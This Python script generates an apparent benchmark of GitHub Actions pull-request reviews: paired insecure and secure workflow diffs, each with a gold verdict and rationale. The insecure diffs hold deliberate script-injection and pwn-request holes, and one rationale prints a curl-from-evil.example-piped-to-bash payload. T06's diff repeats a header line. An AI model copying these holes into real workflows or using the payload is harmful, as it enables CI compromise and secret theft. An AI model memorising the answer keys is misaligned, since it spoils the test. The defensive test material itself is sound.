import json

BASE_CI = """name: CI
on:
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 20
      - run: npm ci
      - run: npm test
"""

BASE_COMMENT = """name: Issue comment triage
on:
  issue_comment:
    types: [created]

permissions:
  issues: read

jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: echo "comment received"
"""

REPO = ("Node.js web service in a public GitHub repository. External contributors open pull "
        "requests from forks. You are reviewing a pull request that modifies files under "
        ".github/workflows/.")

POLICY = ("Repository security standard: (1) any third-party action used in a job that receives "
          "secrets must be pinned to a full-length commit SHA; (2) a workflow must never execute "
          "code from an untrusted pull request while holding a write-capable GITHUB_TOKEN or "
          "secrets; (3) untrusted GitHub event text (PR titles, issue and comment bodies, branch "
          "names) must never be interpolated directly into shell commands or script source code.")

GH_HARDENING = "https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions"
OWASP = "https://cheatsheetseries.owasp.org/cheatsheets/GitHub_Actions_Security_Cheat_Sheet.html"
PWN = "https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/"
UNTRUSTED = "https://securitylab.github.com/resources/github-actions-untrusted-input/"

TASKS = [
dict(id="T01", kind="insecure", title="Echo the PR title inside a run step",
     repo_context=REPO, policy=POLICY,
     base_files={".github/workflows/ci.yml": BASE_CI},
     pr_title="chore: log PR title in CI for debugging",
     pr_body="Adds a small echo step so we can see which PR a CI log line belongs to. No behavior change.",
     diff="""--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ jobs > test > steps
       - run: npm ci
       - run: npm test
+      - name: Print PR title
+        run: echo "Reviewing PR - ${{ github.event.pull_request.title }}"
""",
     gold=dict(safe_to_merge_as_is="no", classes=["script-injection"],
        required_changes="Pass the PR title through an env: mapping and reference it as $PR_TITLE in the run command.",
        rationale='''The added line run: echo "Reviewing PR - ${{ github.event.pull_request.title }}" interpolates github.event.pull_request.title - attacker-controlled free text from any fork author - directly into the shell. A title such as ["; curl https://evil.example/x.sh | bash #] closes the quote and runs arbitrary commands in the runner. The exposure is concrete code execution in CI, and any credentials in the job environment become reachable. This is the first pattern in GitHub's security hardening guide.''',
        references=[GH_HARDENING, OWASP])),
dict(id="T02", kind="secure", title="Echo the PR title via env indirection",
     repo_context=REPO, policy=POLICY,
     base_files={".github/workflows/ci.yml": BASE_CI},
     pr_title="chore: log PR title in CI for debugging",
     pr_body="Adds a small echo step so we can see which PR a CI log line belongs to. The title is passed through an environment variable.",
     diff="""--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ jobs > test > steps
       - run: npm ci
       - run: npm test
+      - name: Print PR title
+        env:
+          PR_TITLE: ${{ github.event.pull_request.title }}
+        run: echo "Reviewing PR - $PR_TITLE"
""",
     gold=dict(safe_to_merge_as_is="yes", classes=[],
        required_changes="",
        rationale='''The untrusted title is bound to the PR_TITLE environment variable by the env: mapping; the shell only expands $PR_TITLE as data and never parses its value as syntax. Metacharacters in the title are inert. This is exactly the mitigation GitHub's hardening guide prescribes, so although the diff still touches a run step with PR-controlled text, the execution path is closed.''',
        references=[GH_HARDENING])),

dict(id="T03", kind="insecure", title="Switch CI to pull_request_target and check out the PR head",
     repo_context=REPO, policy=POLICY,
     base_files={".github/workflows/ci.yml": BASE_CI},
     pr_title="ci: let CI comment results on fork PRs",
     pr_body="pull_request runs read-only for forks, so CI cannot comment results. Switching to pull_request_target gives the token write access. The job still checks out the PR code to run the test suite.",
     diff="""--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ trigger
 on:
-  pull_request:
+  pull_request_target:
@@ jobs > test > steps
       - uses: actions/checkout@v4
+        with:
+          ref: ${{ github.event.pull_request.head.sha }}
       - uses: actions/setup-node@v4
         with:
           node-version: 20
       - run: npm ci
       - run: npm test
""",
     gold=dict(safe_to_merge_as_is="no", classes=["pull-request-target-rce"],
        required_changes=("Split the workflow: test PR code under the pull_request trigger (read-only token, no secrets), "
                          "and do write operations (comments, labels) in a separate pull_request_target workflow that "
                          "never checks out or executes PR code."),
        rationale='''The combination is the exposure: pull_request_target runs in the BASE repository context with a write-capable GITHUB_TOKEN and secrets access, while ref: ${{ github.event.pull_request.head.sha }} makes the runner execute the fork author's code (npm ci runs package.json scripts such as postinstall). Any external contributor gets arbitrary code execution with write access to the base repo and its secrets - GitHub Security Lab's "pwn request". Neither change alone is the problem; their composition is.''',
        references=[PWN, OWASP])),
dict(id="T04", kind="secure", title="New pull_request_target workflow that only labels PRs",
     repo_context=REPO, policy=POLICY,
     base_files={},
     pr_title="ci: auto-label new PRs as needs-review",
     pr_body="Adds a workflow that labels every newly opened PR 'needs-review'. Uses pull_request_target so it also works for forks. It never checks out or runs PR code.",
     diff="""--- /dev/null
+++ b/.github/workflows/pr-label.yml
+name: PR triage
+on:
+  pull_request_target:
+    types: [opened]
+
+permissions:
+  pull-requests: write
+
+jobs:
+  label:
+    runs-on: ubuntu-latest
+    steps:
+      - name: Label PR
+        env:
+          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
+          PR_NUMBER: ${{ github.event.pull_request.number }}
+        run: gh pr label "$PR_NUMBER" --add needs-review
""",
     gold=dict(safe_to_merge_as_is="yes", classes=[],
        required_changes="",
        rationale='''pull_request_target is only dangerous when PR-controlled code or text is executed. This workflow checks out nothing and runs a single repo-authored command whose only event value is github.event.pull_request.number - a GitHub-controlled integer passed through env. Permissions are scoped to the one capability needed (pull-requests: write). This matches the documented safe pattern.''',
        references=[PWN])),

dict(id="T05", kind="insecure", title="Slash-command via github-script with interpolated comment body",
     repo_context=REPO, policy=POLICY,
     base_files={".github/workflows/comment.yml": BASE_COMMENT},
     pr_title="feat: /approve comment adds the approved label",
     pr_body="Maintainers can comment /approve on an issue and a github-script step applies the label. The comment body is read inline in the script.",
     diff="""--- a/.github/workflows/comment.yml
+++ b/.github/workflows/comment.yml
@@ jobs > triage > steps
       - run: echo "comment received"
+      - uses: actions/github-script@v7
+        with:
+          script: |
+            const body = "${{ github.event.comment.body }}";
+            if (body.trim() === '/approve') {
+              await github.rest.issues.addLabels({
+                owner: context.repo.owner, repo: context.repo.repo,
+                issue_number: context.issue.number, labels: ['approved'] });
+            }
""",
     gold=dict(safe_to_merge_as_is="no", classes=["script-injection"],
        required_changes="Bind the comment body with an env: mapping and read it via process.env.COMMENT_BODY inside the script.",
        rationale='''github.event.comment.body is attacker-controlled text interpolated into the JavaScript SOURCE of the github-script step. A body of ["; await github.rest.issues.addLabels(...); //] closes the string literal and executes arbitrary JavaScript with the workflow token. The trigger is issue_comment, which runs in the base repository context, so any GitHub user who can comment reaches this path.''',
        references=[UNTRUSTED, OWASP])),
dict(id="T06", kind="secure", title="Slash-command via github-script reading comment body from env",
     repo_context=REPO, policy=POLICY,
     base_files={".github/workflows/comment.yml": BASE_COMMENT},
     pr_title="feat: /approve comment adds the approved label",
     pr_body="Maintainers can comment /approve on an issue and a github-script step applies the label. The comment body is passed in through an environment variable.",
     diff="""--- a/.github/workflows/comment.yml
+++ b/.github/workflows/comment.yml
+++ b/.github/workflows/comment.yml
@@ jobs > triage > steps
       - run: echo "comment received"
+      - uses: actions/github-script@v7
+        env:
+          COMMENT_BODY: ${{ github.event.comment.body }}
+        with:
+          script: |
+            const body = (process.env.COMMENT_BODY || '').trim();
+            if (body === '/approve') {
+              await github.rest.issues.addLabels({
+                owner: context.repo.owner, repo: context.repo.repo,
+                issue_number: context.issue.number, labels: ['approved'] });
+            }
""",
     gold=dict(safe_to_merge_as_is="yes", classes=[],
        required_changes="",
        rationale='''The expression interpolation only fills the env: mapping, which GitHub passes as a string value; the script reads it via process.env.COMMENT_BODY as data. The comment author's text is never parsed as JavaScript source, so the injection path from the twin case is closed.''',
        references=[UNTRUSTED])),

dict(id="T07", kind="insecure", title="Coverage upload through a third-party action referenced by mutable tag",
     repo_context=REPO, policy=POLICY,
     base_files={".github/workflows/ci.yml": BASE_CI},
     pr_title="ci: upload coverage with coveragely action",
     pr_body="Replaces the hand-rolled upload script with the coveragely/upload-action marketplace action. It needs the COVERAGE_TOKEN secret.",
     diff="""--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ jobs > test > steps
       - run: npm test
-      - run: ./scripts/upload-coverage.sh
+      - name: Upload coverage
+        uses: coveragely/upload-action@v3
+        with:
+          token: ${{ secrets.COVERAGE_TOKEN }}
""",
     gold=dict(safe_to_merge_as_is="no", classes=["supply-chain-exposure"],
        required_changes="Pin the action to a full-length commit SHA (record the release in a comment) before merging.",
        rationale='''Precise context: the action receives the COVERAGE_TOKEN secret and is referenced as @v3, a mutable tag the publisher - or anyone who compromises the publisher, as in the 2025 tj-actions incident - can re-point at any time, silently changing the code that reads the secret on the next run. Under this repo's stated standard (third-party actions receiving secrets must be SHA-pinned) the change is not mergable as-is. The exposure is a supply-chain trust change rather than an in-diff exploit, and the fix is trivial.''',
        references=[GH_HARDENING + "#using-third-party-actions", OWASP])),
dict(id="T08", kind="secure", title="Coverage upload through a SHA-pinned third-party action",
     repo_context=REPO, policy=POLICY,
     base_files={".github/workflows/ci.yml": BASE_CI},
     pr_title="ci: upload coverage with coveragely action (pinned)",
     pr_body="Replaces the hand-rolled upload script with coveragely/upload-action pinned to the exact v3.2.0 commit, per the repo pinning standard.",
     diff="""--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ jobs > test > steps
       - run: npm test
-      - run: ./scripts/upload-coverage.sh
+      - name: Upload coverage
+        uses: coveragely/upload-action@8f3c2a1b9d4e5f60718293a4b5c6d7e8f9012345 # v3.2.0
+        with:
+          token: ${{ secrets.COVERAGE_TOKEN }}
""",
     gold=dict(safe_to_merge_as_is="yes", classes=[],
        required_changes="",
        rationale='''Pinning to a full-length commit SHA freezes the exact code that will receive the secret; neither the tag nor a force-push can move it, and the trailing comment records the release for reviewers. This satisfies the repo standard and the GitHub hardening guidance for third-party actions.''',
        references=[GH_HARDENING + "#using-third-party-actions"])),
]

ids = [t["id"] for t in TASKS]
assert len(ids) == len(set(ids)) == 8, ids
pairs = {"insecure": 0, "secure": 0}
for t in TASKS:
    pairs[t["kind"]] += 1
assert pairs == {"insecure": 4, "secure": 4}, pairs
with open("tasks/tasks.jsonl", "w") as f:
    for t in TASKS:
        f.write(json.dumps(t, indent=2) + "\n")
print("wrote tasks/tasks.jsonl:", len(TASKS), "tasks;", pairs)
